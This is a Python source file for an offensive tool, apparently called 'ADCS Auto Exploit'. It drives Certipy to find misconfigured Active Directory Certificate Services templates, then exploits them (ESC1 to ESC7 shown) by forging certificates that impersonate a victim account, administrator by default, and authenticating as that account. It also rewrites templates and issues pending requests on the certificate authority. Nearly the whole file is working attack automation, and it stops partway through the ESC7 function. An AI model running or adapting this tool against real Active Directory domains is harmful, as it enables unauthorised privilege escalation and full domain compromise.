#!/usr/bin/env python3

import os
import argparse
import subprocess
from colorama import Fore
from datetime import datetime
import re
import time
import sys

# Color setup
yellow = Fore.YELLOW
green = Fore.GREEN
red = Fore.RED
cyan = Fore.CYAN
blue = Fore.BLUE
reset = Fore.RESET

# Time-based filename suffix
timestamp = datetime.now().strftime("%Y-%m-%d_%H-%M-%S")

# Argument parsing
parser = argparse.ArgumentParser(description=(f"{red}ADCS Auto Exploit{reset}\n\n"
    "Examples:\n\n"
    f"{yellow}esc.py -d lab.local -u blwasp -p 'Password123!' -v administrator -D 10.129.107.232 -t lab-dc.lab.local{reset}\n"
    f"{yellow}esc.py -d lab.local -u blwasp -H :f4ab68f27303bcb4024650d8fc5f973a -v administrator -D 10.129.107.232 -t lab-dc.lab.local{reset}\n"
    f"{yellow}esc.py -d lab.local -u blwasp -k -v administrator -D 10.129.107.232 -t lab-dc.lab.local{reset}\n"
    f"{yellow}esc.py -d lab.local -u blwasp -K blwasp.ccache -v administrator -D 10.129.107.232 -t lab-dc.lab.local{reset}"),
    formatter_class=argparse.RawTextHelpFormatter)
parser.add_argument("-d", "--domainname", required=True, help="Domain Name")
parser.add_argument("-D", "--dcip", required=True, help="DCIP")
parser.add_argument("-u", "--username", required=True, help="Username")
parser.add_argument("-p", "--password", default=None, help="Password")
parser.add_argument("-H", "--hashes", default=None, help="NTLM hash (format: LMHASH:NTHASH or :NTHASH)")
parser.add_argument("-k", "--kerberos", action="store_true", help="Use Kerberos auth (ccache from KRB5CCNAME env var)")
parser.add_argument("-K", "--ccache", default=None, help="Path to ccache file (sets KRB5CCNAME and implies -k)")
parser.add_argument("-v", "--victim", default="administrator", help="User to run against if not administrator (administrator is default)")
parser.add_argument("-t", "--target", required=True, help="FQDN of Certificate Authority (DNS name in certificate) (ex CA.NWRT.LOCAL)")
parser.add_argument("-5", "--esc5", action="store_true", help="Run ESC5, usually certipy does not see this one")
parser.add_argument("-10", "--esc10", action="store_true", help="Run ESC10, this cannot be tested for by Certipy Find")
parser.add_argument("-r", "--revert", action="store_true", help="Used after running ESC4, this will revert template back to original template")
parser.add_argument("-j", "--json", help="JSON template used with revert command, only use after exploitation with ESC4")
parser.add_argument("-e", "--templ", help="Template name used with revert command (which template had ESC4 vulnerable)")
parser.add_argument("-pr", "--proxy", action="store_true", help="If going through proxychains (still do a proxychains -q python3 esc.py...)")
parser.add_argument("-rt", "--relay-template", dest="relay_template", default="DomainController", help="Certificate template for ESC8/ESC11 relay (default: DomainController)")
parser.add_argument("-T", "--timeout", type=int, default=None, help="Timeout in seconds for certipy connections (passed as -timeout to certipy-ad)")
parser.add_argument("-c", "--certipyfile", help="Path to existing certipy find output file (skip running certipy find again)")
parser.add_argument("-b", "--bin", dest="certipy_bin", default=None, help="Certipy binary name (default: auto-detect certipy-ad or certipy)")

args = parser.parse_args()

# Validate that --json is only used with --revert
if args.json and not args.revert:
    parser.error("--json can only be used with --revert")

if args.templ and not args.revert:
    parser.error("--templ can only be used with --revert")

if args.revert:
    if not args.json:
        parser.error("--json is required with --revert")
    if not args.templ:
        parser.error("--templ is required with --revert")

# Detect certipy binary
import shutil
if args.certipy_bin:
    CERTIPY = args.certipy_bin
elif shutil.which("certipy-ad"):
    CERTIPY = "certipy-ad"
elif shutil.which("certipy"):
    CERTIPY = "certipy"
else:
    print(f"{Fore.RED}[-] Neither certipy-ad nor certipy found in PATH!{Fore.RESET}")
    sys.exit(1)
print(f"{Fore.GREEN}[+] Using certipy binary: {Fore.CYAN}{CERTIPY}{Fore.RESET}")

# Extract arguments
username = args.username
password = args.password
hashes = args.hashes
use_kerberos = args.kerberos
ccache_file = args.ccache
domain = args.domainname
ip = args.dcip
victim = args.victim
target = args.target
five = args.esc5
ten = args.esc10
proxy = args.proxy
timeout = args.timeout
msg = f"{green}[*] Running: {cyan}"

if ccache_file:
    use_kerberos = True
    os.environ["KRB5CCNAME"] = ccache_file
    print(f"{green}[+] Set KRB5CCNAME={ccache_file}{reset}")

if not password and not hashes and not use_kerberos:
    parser.error("Either -p/--password, -H/--hashes, or -k/--kerberos is required")

if use_kerberos:
    if "KRB5CCNAME" not in os.environ and not ccache_file:
        print(f"{yellow}[!] Warning: -k specified but KRB5CCNAME not set. Certipy will try to find a ccache.{reset}")
    certipy_cred = "-k"
    nxc_cred = "--use-kcache"
    impacket_cred = "-k -no-pass"
    print(f"{green}[+] Using Kerberos authentication (ccache: {os.environ.get('KRB5CCNAME', 'default')}){reset}")
elif hashes:
    certipy_cred = f"-hashes {hashes}"
    nxc_cred = f"-H {hashes.split(':')[-1]}"
    impacket_cred = f"-hashes {hashes}"
else:
    certipy_cred = f"-p '{password}'"
    nxc_cred = f"-p '{password}'"
    impacket_cred = f"'{password}'"

auth_cmd = f"{CERTIPY} auth -pfx {victim}.pfx -dc-ip {ip} -domain {domain}" + (f" -timeout {timeout}" if timeout else "")

#Utilized to compile certipy and esc together
#certipy_exe = os.path.join(os.path.dirname(sys.argv[0]), "certipy")

def add_proxy_opts(cmd):
    global proxy, ip, timeout
    if proxy:
        if not ip:
            print("[-] Proxy enabled but no DC IP provided!")
            return cmd
        cmd = f"{cmd} -dns-tcp -ns {ip}"
    if timeout is not None:
        cmd = f"{cmd} -timeout {timeout}"
    return cmd

def describe_esc(esc):
    descriptions = {
        "ESC1": f"{red}Enrollee supplies subject and template allows client authentication.{reset}",
        "ESC2": f"{red}Template can be used for any purpose.{reset}",
        "ESC3": f"{red}Template has Certificate Request Agent EKU set.{reset}",
        "ESC4": f"{red}User has enrollment rights and SAN control (e.g., spoof DC).{reset}",
        "ESC5": f"{red}user can modify certificate template access control lists (e.g., Role Based Constrained Delegation RBCD){reset}",
        "ESC6": f"{red}Vulnerable if EDITF_ATTRIBUTESUBJECTALTNAME2 flag is set (patched in May 2022 due to CVE-2022-26923){reset}",
        "ESC7": f"{red}Vulnerable if EDITF_ATTRIBUTESUBJECTALTNAME2 can be modified (need administrator CA rights or ManageCA rights over CA){reset}",
        "ESC8": f"{red}Vulnerable web enrollment endpoint anbd at least one certificate template enabled that allows domain computer enrollment and client authentication{reset}",
        "ESC9": f"{red}Dangerous permissions allow tampering with template ACLs.{reset}",
        "ESC10": f"{red}Abuses StrongCertificateBindingEnforcement or CertificateMappingMethods registry keys and spoofs UPN{reset}",
        "ESC11": f"{red}Abuses IF_ENFORCEENCRYPTICERTREQUEST between client and CA{reset}",
        "ESC13": f"{red}Issuance policy linked to privileged group via msDS-OIDToGroupLink (inherits group permissions via TGT){reset}",
        "ESC15": f"{red}V1 schema template allows application policy injection (CVE-2024-49019, unpatched CAs only){reset}",
        "ESC16": f"{red}SID extension disabled globally on CA, all templates vulnerable to UPN mapping abuse{reset}",
        "ESC17": f"{red}Server Auth + Enrollee Supplies Subject, enables server impersonation (WSUS hijack, MitM, etc.){reset}"
    }
    return descriptions.get(esc, "Unknown vulnerability.")

def parse_find_output(file_path):
    parsed_templates = []
    ca_vulns = []
    ca_name = None
    current_template = None
    current_ca = None
    current_escs = []

    if not file_path or not os.path.exists(file_path):
        print(f"{red}[-] Cannot parse output file: {file_path} {reset}")
        return parsed_templates, ca_vulns, ca_name

    with open(file_path, "r", encoding="utf-8", errors="ignore") as f:
        lines = f.readlines()

    for i, line in enumerate(lines):
        line = line.strip()

        # Detect CA name (global)
        if line.startswith("CA Name") and ":" in line:
            ca_name = line.split(":", 1)[1].strip()

        # Detect Certificate Authority (per-template)
        elif line.startswith("Certificate Authorities") and ":" in line:
            current_ca = line.split(":", 1)[1].strip()

        # Detect start of new template block
        elif line.startswith("Template Name") and ":" in line:
            # Save previous template if populated
            if current_template and current_ca and current_escs:
                parsed_templates.append({
                    "template": current_template,
                    "ca": current_ca,
                    "escs": current_escs.copy()
                })
            current_template = line.split(":", 1)[1].strip()
            current_escs = []

        # Match *any* ESCx line anywhere
        elif re.match(r"(ESC\d+)", line):
            matches = re.findall(r"(ESC\d+)", line)
            for esc in matches:
                if current_template:
                    if esc not in current_escs:
                        current_escs.append(esc)
                else:
                    if esc not in ca_vulns:
                        ca_vulns.append(esc)

    # Final flush
    if current_template and current_ca and current_escs:
        parsed_templates.append({
            "template": current_template,
            "ca": current_ca,
            "escs": current_escs.copy()
        })

    # Template-level ESC summary
    if parsed_templates:
        print(f"{green}[+] Parsed Vulnerable Templates:{reset}")
        for idx, entry in enumerate(parsed_templates, 1):
            print(f"  [{idx}] Template: {entry['template']} (CA: {entry['ca']})")
            for esc in entry['escs']:
                print(f"      -> {esc}: {describe_esc(esc)}")
            if idx != len(parsed_templates):
                print()
    else:
        print(f"{yellow}[!] No vulnerable templates parsed.{reset}")

    # CA-level ESC summary
    if ca_vulns:
        print(f"\n{green}[+] Parsed CA-Level ESCs:{reset}")
        for idx, esc in enumerate(ca_vulns, 1):
            print(f"[{idx}] {esc} - {describe_esc(esc)}")
            if idx != len(ca_vulns):
                print()

    return parsed_templates, ca_vulns, ca_name

#def parse_find_output(file_path):
#    parsed_templates = []
#    ca_vulns = []
#    ca_name = None
#    current_template = None
#    current_ca = None
#    current_escs = []
#
#    if not file_path or not os.path.exists(file_path):
#        print(f"{red}[-] Cannot parse output file: {file_path} {reset}")
#        return parsed_templates, ca_vulns, ca_name
#
#    with open(file_path, "r") as f:
#        lines = f.readlines()
#
#    i = 0
#    while i < len(lines):
#        line = lines[i].strip()
#
#        if line.startswith("Template Name") and ":" in line:
#            if current_template and current_ca and current_escs:
#                parsed_templates.append({
#                    "template": current_template,
#                    "ca": current_ca,
#                    "escs": current_escs.copy()
#                })
#            current_template = line.split(":", 1)[1].strip()
#            current_escs = []
#
#        elif line.startswith("Certificate Authorities") and ":" in line:
#            current_ca = line.split(":", 1)[1].strip()
#
#        elif line.startswith("CA Name") and ":" in line:
#            ca_name = line.split(":", 1)[1].strip()
#
#        elif line.startswith("[!] Vulnerabilities") or line.startswith("Vulnerabilities"):
#            j = i + 1
#            while j < len(lines):
#                vuln_line = lines[j].strip()
#                match = re.match(r"^(ESC\d+)", vuln_line)
#                if match:
#                    esc = match.group(1)
#                    if current_template:
#                        if esc not in current_escs:
#                            current_escs.append(esc)
#                    else:
#                        if esc not in ca_vulns:
#                            ca_vulns.append(esc)
#                elif vuln_line == "" or vuln_line.startswith("Template Name"):
#                    break
#                j += 1
#            i = j - 1
#
#        i += 1
#
#    if current_template and current_ca and current_escs:
#        parsed_templates.append({
#            "template": current_template,
#            "ca": current_ca,
#            "escs": current_escs.copy()
#        })
#
#    # Print summary cleanly
#    # Template summary
#    if parsed_templates:
#        print(f"{green}[+] Parsed Vulnerable Templates:{reset}")
#        for idx, entry in enumerate(parsed_templates, 1):
#            print(f"  [{idx}] Template: {entry['template']} (CA: {entry['ca']})")
#            for esc in entry['escs']:
#                print(f"      -> {esc}: {describe_esc(esc)}")
#            if idx != len(parsed_templates):
#                print()  # Blank line between templates, but not after last one
#    else:
#        print(f"{yellow}[!] No vulnerable templates parsed.{reset}")
#    
#    # CA-level ESCs summary
#    if ca_vulns:
#        print(f"\n{green}[+] Parsed CA-Level ESCs:{reset}")
#        for idx, esc in enumerate(ca_vulns, 1):
#            print(f"[{idx}] {esc} - {describe_esc(esc)}")
#            if idx != len(ca_vulns):
#                print()  # Blank line between CA-level ESCs
#
#    return parsed_templates, ca_vulns, ca_name

def choose_template_and_esc(templates):
    if not templates:
        print(f"{red}[-] No templates to choose from.{reset}")
        return None, None

    print(f"\n{green}[+] Parsed Vulnerable Templates:{reset}")
    for idx, entry in enumerate(templates, 1):
        print(f"  [{idx}] Template: {entry['template']} (CA: {entry['ca']})")
        for esc in entry['escs']:
            print(f"      -> {esc}: {describe_esc(esc)}")

    while True:
        choice = input(f"\n{cyan}[?] Enter the number of the template you'd like to exploit (or 'q' to quit): {reset}")
        if choice.lower() == 'q':
            return None, None
        if choice.isdigit() and 1 <= int(choice) <= len(templates):
            selected = templates[int(choice) - 1]
            break
        else:
            print(f"{red}[-] Invalid input. Try again.{reset}")

    if len(selected["escs"]) == 1:
        print(f"{green}[+] Auto-selected {selected['escs'][0]} for template {selected['template']}{reset}")
        return selected, selected["escs"][0]

    print(f"\n{green}[+] {selected['template']} is vulnerable to the following:{reset}")
    for i, esc in enumerate(selected["escs"], 1):
        print(f"  [{i}] {esc} - {describe_esc(esc)}")

    while True:
        esc_choice = input(f"{cyan}[?] Choose which ESC you'd like to exploit: {reset}")
        if esc_choice.isdigit() and 1 <= int(esc_choice) <= len(selected["escs"]):
            chosen_esc = selected["escs"][int(esc_choice) - 1]
            return selected, chosen_esc
        else:
            print(f"{red}[-] Invalid ESC choice. Try again.{reset}")


def revert_esc4(template_name, ca_name, json_file):
    print(f"{green}[+] Reverting {args.json} back to orginial template{reset}")
    print(f"{red}[!] When asked, y to both questions{reset}")
    time.sleep(3)
    cmd = add_proxy_opts(f"{CERTIPY} template -u '{username}@{domain}' {certipy_cred} -template {args.templ} -write-configuration {args.json}")
    print(f"{msg} {cyan}{cmd} {reset}")
    subprocess.call(cmd, shell=True)

def run_certipy_find():
    t_opt = f" -timeout {timeout}" if timeout else ""
    if proxy:
        output_filename = f"certipy_find_{timestamp}.txt"

        # First attempt (fast, may fail parsing under proxychains)
        cmd1 = f"{CERTIPY} find -u '{username}@{domain}' {certipy_cred} -dc-ip {ip} -dns-tcp -ns {ip}{t_opt} -stdout -enabled -vulnerable | tee {output_filename}"
        print(f"{msg} {cyan}{cmd1} {reset}")
        subprocess.call(cmd1, shell=True)

        # Fallback always runs next — deeper but more resilient to partial parsing
        print(f"{yellow}[*] Running again without -enabled and -vulnerable due to proxychains limitations{reset}")
        cmd2 = f"{CERTIPY} find -u '{username}@{domain}' {certipy_cred} -dc-ip {ip} -dns-tcp -ns {ip}{t_opt} -stdout | tee {output_filename}"
        subprocess.call(cmd2, shell=True)

        return output_filename
    else:
        output_filename = f"certipy_find_{timestamp}.txt"
        cmd = f"{CERTIPY} find -u '{username}@{domain}' {certipy_cred} -dc-ip {ip}{t_opt} -stdout -vulnerable -enabled | tee {output_filename}"
        print(f"{msg} {cyan}{cmd} {reset}")
        subprocess.call(cmd, shell=True)
        return output_filename

def extract_sid(output):
    for line in output.splitlines():
        if "objectSid" in line and ":" in line:
            return line.split(":", 1)[1].strip()
    return None

def get_sid_from_command(cmd):
    result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
    if result.returncode != 0:
        print(f"{red}[-] Command failed: {cmd}{reset}")
        return None
    return extract_sid(result.stdout)

def resolve_machine_subject(coerce_ip):
    """Auto-resolve the certificate subject DN for a machine being coerced."""
    print(f"{green}[*] Resolving hostname for {coerce_ip} via SMB...{reset}")
    result = subprocess.run(
        ["nxc", "smb", coerce_ip],
        capture_output=True, text=True
    )
    hostname = None
    for line in result.stdout.splitlines():
        m = re.search(r'\(name:(\S+)\)', line)
        if m:
            hostname = m.group(1)
            break

    if not hostname:
        print(f"{red}[-] Could not resolve hostname via SMB for {coerce_ip}{reset}")
        hostname = input(f"{cyan}[?] Enter hostname manually (e.g., DC01): {reset}").strip()
        if not hostname:
            return None

    print(f"{green}[+] Hostname: {cyan}{hostname}{reset}")

    base_dn = ",".join(f"DC={p}" for p in domain.split("."))
    ldap_filter = f"(&(objectClass=computer)(cn={hostname}))"

    try:
        if use_kerberos:
            ldap_cmd = [
                "ldapsearch", "-Y", "GSSAPI", "-H", f"ldap://{ip}",
                "-b", base_dn, ldap_filter, "distinguishedName", "-LLL"
            ]
        else:
            ldap_cmd = [
                "ldapsearch", "-x", "-H", f"ldap://{ip}",
                "-D", f"{username}@{domain}",
                "-b", base_dn, ldap_filter, "distinguishedName", "-LLL"
            ]
            if password:
                ldap_cmd.insert(6, "-w")
                ldap_cmd.insert(7, password)
        result = subprocess.run(
            ldap_cmd,
            capture_output=True, text=True, timeout=10
        )
        for line in result.stdout.splitlines():
            if line.startswith("dn:"):
                dn = line.split(":", 1)[1].strip()
                print(f"{green}[+] LDAP DN: {cyan}{dn}{reset}")
                return dn
    except (subprocess.TimeoutExpired, FileNotFoundError) as e:
        print(f"{yellow}[!] LDAP lookup failed ({e}){reset}")

    subject = f"CN={hostname},{base_dn}"
    print(f"{yellow}[!] Constructed subject: {cyan}{subject}{reset}")
    return subject

def normalize_relay_target(raw_target, scheme="http"):
    """Normalize a relay target URL — strip paths, ensure scheme prefix."""
    raw_target = raw_target.strip()
    if "://" in raw_target:
        s, rest = raw_target.split("://", 1)
        host = rest.split("/")[0]
        return f"{s}://{host}"
    return f"{scheme}://{raw_target}"

def run_cert_request_auto(ca, template, victim):
    req_cmd = [
        CERTIPY, "req",
        "-u", f"{username}@{domain}",
    ]
    if use_kerberos:
        req_cmd += ["-k"]
    elif hashes:
        req_cmd += ["-hashes", hashes]
    else:
        req_cmd += ["-p", password]
    req_cmd += [
        "-ca", ca,
        "-template", template,
        "-upn", victim
    ]
    if timeout is not None:
        req_cmd += ["-timeout", str(timeout)]
    
    print(f"{msg} {' '.join(req_cmd)} {reset}")
    print(f"{red}[!] Attempting certificate request, will auto-save key if prompted{reset}")

    proc = subprocess.Popen(req_cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, stdin=subprocess.PIPE, text=True)
    stdout, _ = proc.communicate(input="y\n")  # Send 'y' if prompted

    request_id = None
    key_file = None

    # Print and parse output
    for line in stdout.splitlines():
        print(line.strip())

        if not request_id:
            match = re.search(r"Request ID is (\d+)", line)
            if match:
                request_id = match.group(1)

        if not key_file:
            match_key = re.search(r"Saving private key to '(.+\.key)'", line)
            if match_key:
                key_file = match_key.group(1)

    # Print summary
    if request_id:
        print(f"{green}[+] Extracted Request ID: {request_id}{reset}")
    else:
        print(f"{yellow}[!] Request ID not found in output{reset}")

    if key_file:
        print(f"{green}[+] Private key saved as: {key_file}{reset}")
    else:
        print(f"{yellow}[!] Private key filename not detected{reset}")

    # Show exit code info
    if proc.returncode != 0:
        print(f"{yellow}[!] Certipy exited with code {proc.returncode} — might indicate failure, but continuing if Request ID found.{reset}")

    return request_id, key_file

def run_esc1(template, ca):
    print(f"{green}[*] Running ESC1 attack using Template: {template}, CA: {ca} {reset}")

    sid_cmd = add_proxy_opts(f"{CERTIPY} account -u '{username}@{domain}' {certipy_cred} -dc-ip {ip} -user {victim} read")
    print(f"{msg} Getting victim SID with: {cyan}{sid_cmd} {reset}")

    sid = get_sid_from_command(sid_cmd)
    if sid:
        print(f"{green}[*] Victim SID is: {red}{sid} {reset}")
    else:
        print(f"{red}[-] Failed to extract SID for victim user {victim} {reset}")
        return

    # Try with -sid first (certipy v5 style)
    esc1_cmd = add_proxy_opts(f"{CERTIPY} req -u '{username}@{domain}' {certipy_cred} -dc-ip {ip} -template {template} -ca {ca} -target {target} -sid {sid} -upn {victim}")
    print(f"{msg} ESC1 attack with: {cyan}{esc1_cmd} {reset}")
    ret = subprocess.call(esc1_cmd, shell=True)

    if ret != 0 or not os.path.exists(f"{victim}.pfx"):
        print(f"{yellow}[!] First attempt failed, retrying without -sid (certipy v4 style){reset}")
        esc1_cmd_nosid = add_proxy_opts(f"{CERTIPY} req -u '{username}@{domain}' {certipy_cred} -dc-ip {ip} -template {template} -ca {ca} -target {target} -upn {victim}")
        print(f"{msg} ESC1 fallback with: {cyan}{esc1_cmd_nosid} {reset}")
        subprocess.call(esc1_cmd_nosid, shell=True)

    print(f"{msg} Running {cyan}{auth_cmd}{reset}")
    subprocess.call(auth_cmd, shell=True)

def run_esc2(template, ca):
    print(f"{green}[*] Running ESC2 attack using Template: {template}, CA: {ca} {reset}")

    sid_cmd = add_proxy_opts(f"{CERTIPY} account -u '{username}@{domain}' {certipy_cred} -dc-ip {ip} -user {victim} read")
    print(f"{msg} Getting victim SID with: {cyan}{sid_cmd} {reset}")
    sid = get_sid_from_command(sid_cmd)

    if sid:
        print(f"{green}[*] Victim SID is: {red}{sid} {reset}")
    else:
        print(f"{red}[-] Failed to extract SID for victim user {victim} {reset}")
        return

    sid_cmd_username = add_proxy_opts(f"{CERTIPY} account -u '{username}@{domain}' {certipy_cred} -dc-ip {ip} -user {username} read")
    print(f"{msg} Getting {username} SID with: {cyan}{sid_cmd_username} {reset}")
    sid_user = get_sid_from_command(sid_cmd_username)

    if sid_user:
        print(f"{green}[*] Your SID is: {red}{sid_user} {reset}")
    else:
        print(f"{red}[-] Failed to extract SID for user {username} {reset}")
        return

    esc2_cmd = add_proxy_opts(f"{CERTIPY} req -u '{username}@{domain}' {certipy_cred} -dc-ip {ip} -template {template} -ca {ca} -target {target} -sid {sid_user}")
    print(f"{msg} ESC2 attack with: {cyan}{esc2_cmd} {reset}")
    subprocess.call(esc2_cmd, shell=True)

    esc2_pfx_cmd = add_proxy_opts(f"{CERTIPY} req -u '{username}@{domain}' {certipy_cred} -dc-ip {ip} -template user -ca {ca} -target {target} -pfx {username}.pfx -on-behalf-of {domain}\\{victim} -sid {sid}")
    print(f"{msg} Running {cyan}{esc2_pfx_cmd}{reset}")
    subprocess.call(esc2_pfx_cmd, shell=True)

def run_esc2_1(template, ca):
    print(f"{green}[*] Running ESC2 attack using Template: {template}, CA: {ca} {reset}")

    sid_cmd = add_proxy_opts(f"{CERTIPY} account -u '{username}@{domain}' {certipy_cred} -dc-ip {ip} -user {victim} read")
    print(f"{msg} Getting victim SID with: {cyan}{sid_cmd} {reset}")
    sid = get_sid_from_command(sid_cmd)

    if sid:
        print(f"{green}[*] Victim SID is: {red}{sid} {reset}")
    else:
        print(f"{red}[-] Failed to extract SID for victim user {victim} {reset}")
        return

    sid_cmd_username = add_proxy_opts(f"{CERTIPY} account -u '{username}@{domain}' {certipy_cred} -dc-ip {ip} -user {username} read")
    print(f"{msg} Getting {username} SID with: {cyan}{sid_cmd_username} {reset}")
    sid_user = get_sid_from_command(sid_cmd_username)

    if sid_user:
        print(f"{green}[*] Your SID is: {red}{sid_user} {reset}")
    else:
        print(f"{red}[-] Failed to extract SID for user {username} {reset}")
        return

    esc2_cmd = add_proxy_opts(f"{CERTIPY} req -u '{username}@{domain}' {certipy_cred} -dc-ip {ip} -template {template} -ca {ca} -target {target} -sid {sid} -upn {victim}")
    print(f"{msg} ESC2 attack with: {cyan}{esc2_cmd} {reset}")
    subprocess.call(esc2_cmd, shell=True)

    print(f"{msg} Running {cyan}{auth_cmd}{reset}")
    subprocess.call(auth_cmd, shell=True)

def run_esc3(template, ca):
    print(f"{green}[*] Running ESC3 attack using Template: {template}, CA: {ca} {reset}")

    sid_cmd = add_proxy_opts(f"{CERTIPY} account -u '{username}@{domain}' {certipy_cred} -dc-ip {ip} -user {victim} read")
    print(f"{msg} Getting victim SID with: {cyan}{sid_cmd} {reset}")
    sid = get_sid_from_command(sid_cmd)

    if sid:
        print(f"{green}[*] Victim SID is: {red}{sid} {reset}")
    else:
        print(f"{red}[-] Failed to extract SID for victim user {victim} {reset}")
        return

    sid_cmd_username = add_proxy_opts(f"{CERTIPY} account -u '{username}@{domain}' {certipy_cred} -dc-ip {ip} -user {username} read")
    print(f"{msg} Getting {username} SID with: {cyan}{sid_cmd_username} {reset}")
    sid_user = get_sid_from_command(sid_cmd_username)

    if sid_user:
        print(f"{green}[*] Your SID is: {red}{sid_user} {reset}")
    else:
        print(f"{red}[-] Failed to extract SID for user {username} {reset}")
        return

    esc3_cmd = add_proxy_opts(f"{CERTIPY} req -u '{username}@{domain}' {certipy_cred} -dc-ip {ip} -template {template} -ca {ca} -target {target}")
    print(f"{msg} ESC3 attack with: {cyan}{esc3_cmd} {reset}")
    subprocess.call(esc3_cmd, shell=True)

    esc3_cmd = add_proxy_opts(f"{CERTIPY} req -u '{username}@{domain}' {certipy_cred} -dc-ip {ip} -template user -pfx {username}.pfx -on-behalf-of {domain}\\{victim} -ca {ca} -target {target}")
    print(f"{msg} ESC3 attack with domain account: {cyan}{esc3_cmd} {reset}")
    subprocess.call(esc3_cmd, shell=True)

    print(f"{msg} Running {cyan}{auth_cmd}{reset}")
    subprocess.call(auth_cmd, shell=True)

    esc3_cmd = add_proxy_opts(f"{CERTIPY} req -u '{username}@{domain}' {certipy_cred} -dc-ip {ip} -template user -pfx {username}.pfx -on-behalf-of {victim} -ca {ca} -target {target}")
    print(f"{msg} ESC3 attack with local account: {cyan}{esc3_cmd} {reset}")
    subprocess.call(esc3_cmd, shell=True)

    print(f"{msg} Running {cyan}{auth_cmd}{reset}")
    subprocess.call(auth_cmd, shell=True)

def run_esc4(template,ca):
    tmp_cmd = add_proxy_opts(f"{CERTIPY} template -u '{username}@{domain}' {certipy_cred} -template {template} -dc-ip {ip} -write-default-configuration")
    print(f"{msg} ESC4 attack with: {cyan}{tmp_cmd} {reset}")
    print(f"{red}[!] When certipy asks y/n answer should be y{reset}")
    time.sleep(3)
    subprocess.call(tmp_cmd, shell=True)
    print(f"{red}[!] {template} should now be vulnerable to ESC1{reset}")
    print(f"{red}[!] Run esc.py again and pick and noticed the {template} is vulnerable to ESC1{reset}")
    print(f"{red}[!] To revert to orginial template (needed for cleanup!) run revert with json file that is now within your directory{reset}")

    #sid_cmd = add_proxy_opts(f"{CERTIPY} account -u '{username}@{domain}' {certipy_cred} -dc-ip {ip} -user {victim} read")
    #print(f"{msg} Getting victim SID with: {cyan}{sid_cmd} {reset}")
#
    #sid = get_sid_from_command(sid_cmd)
    #if sid:
    #    print(f"{green}[*] Victim SID is: {red}{sid} {reset}")
    #else:
    #    print(f"{red}[-] Failed to extract SID for victim user {victim} {reset}")
    #    return
#
    #req_cmd = add_proxy_opts(f"{CERTIPY} req -u '{username}@{domain}' {certipy_cred} -dc-ip {ip} -template {template} -upn {victim} -ca {ca} -sid {sid}")
    #print(f"{msg} ESC4 attack with: {cyan}{req_cmd} {reset}")
    #subprocess.call(req_cmd, shell=True)
#
    #auth_cmd1 = add_proxy_opts(f"{CERTIPY} auth -pfx {victim}.pfx -username {victim} -domain {domain}")
    #print(f"{msg}{cyan}{auth_cmd1}{reset}")
    #subprocess.call(auth_cmd1, shell=True)
#
    #tmp_cmd = add_proxy_opts(f"{CERTIPY} template -u '{username}@{domain}' {certipy_cred} -template {template} -write-configuration {template}.json -dc-ip {ip} -no-save")
    #print(f"{red}When certipy asks y/n answer should be y{reset}")
    #subprocess.call(tmp_cmd, shell=True)
    #print(f"{msg}Reset {template} to how we found it{reset}")

def run_esc5(template, ca):
    proxy_opts = f"-ns {ip} -dns-tcp" if proxy else ""
    target_ip = input(f"{cyan}[?] Target IP (ADCS Server): {reset}")

    # Get victim SID
    sid_cmd = add_proxy_opts(f"{CERTIPY} account -u '{username}@{domain}' {certipy_cred} -dc-ip {ip} -user {victim} {proxy_opts} read")
    print(f"{msg} Getting victim SID with: {cyan}{sid_cmd}{reset}")
    sid = get_sid_from_command(sid_cmd)

    if not sid:
        print(f"{red}[-] Failed to extract SID for victim user {victim}{reset}")
        return
    print(f"{green}[*] Victim SID is: {red}{sid}{reset}")

    # Get your SID
    sid_cmd_username = add_proxy_opts(f"{CERTIPY} account -u '{username}@{domain}' {certipy_cred} -dc-ip {ip} -user {username} read")
    print(f"{msg} Getting {username} SID with: {cyan}{sid_cmd_username}{reset}")
    sid_user = get_sid_from_command(sid_cmd_username)

    if not sid_user:
        print(f"{red}[-] Failed to extract SID for user {username}{reset}")
        return
    print(f"{green}[*] Your SID is: {red}{sid_user}{reset}")

    # Perform the initial request with full opts
    base_req_cmd = (
        f"{CERTIPY} req -u '{username}@{domain}' {certipy_cred} "
        f"-target-ip {target_ip} -ca {ca} -dc-ip {ip} -template {template} "
        f"-upn {victim} -sid {sid}"
    )
    req_cmd = add_proxy_opts(base_req_cmd)
    print(f"{msg}{req_cmd}{reset}")
    
    proc = subprocess.Popen(req_cmd, shell=True, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, stdin=subprocess.PIPE, text=True)
    stdout, _ = proc.communicate(input="y\n")

    request_id = None
    key_file = None

    for line in stdout.splitlines():
        print(line.strip())
        match = re.search(r"Request ID is (\d+)", line)
        if match:
            request_id = match.group(1)
        match_key = re.search(r"Saving private key to '(.+\.key)'", line)
        if match_key:
            key_file = match_key.group(1)

    if request_id:
        print(f"{green}[+] Extracted Request ID: {request_id}{reset}")
        # Issue the request
        base_ca_cmd2 = (
            f"{CERTIPY} ca -u '{username}@{domain}' {certipy_cred} "
            f"-target-ip {target_ip} -ca {ca} -dc-ip {ip} "
            f"-issue-request {request_id}"
        )
        ca_cmd2 = add_proxy_opts(base_ca_cmd2)
        print(f"{msg}{ca_cmd2}{reset}")
        subprocess.call(ca_cmd2, shell=True)

        # Retrieve certificate
        base_req_retrieve = (
        f"{CERTIPY} req -u '{username}@{domain}' {certipy_cred} -ca {ca} "
        f"-target-ip {target_ip} -retrieve {request_id} -dc-ip {ip}"
        )
        req_retrieve = add_proxy_opts(base_req_retrieve)
        print(f"{msg}{req_retrieve}{reset}")
        subprocess.call(req_retrieve, shell=True)
    else:
        print(f"{red}[-] Cannot issue or retrieve without request ID!{reset}")

    # Attempt auth
    a_cmd = add_proxy_opts(f"{CERTIPY} auth -pfx {victim}.pfx -domain {domain} -dc-ip {ip}")
    print(f"{msg}: {cyan}{a_cmd}{reset}")
    subprocess.call(a_cmd, shell=True)

def run_esc6(ca):
    req_cmd = add_proxy_opts(f"{CERTIPY} req -u '{username}@{domain}' {certipy_cred} -ca {ca} -template user -upn {victim}")
    print(f"{msg}{req_cmd}{reset}")
    subprocess.call(req_cmd, shell=True)
    a_cmd = add_proxy_opts(f"{CERTIPY} auth -pfx {victim}.pfx -domain {domain} -dc-ip {ip}")
    print(f"{msg}: {cyan}{a_cmd} {reset}")
    subprocess.call(a_cmd, shell=True)

def run_esc7(ca):
    # Enable SubCA template first
    ca_cmd = add_proxy_opts(f"{CERTIPY} ca -u '{username}@{domain}' {certipy_cred} -ca {ca} -target {target} -enable-template 'SubCA'")
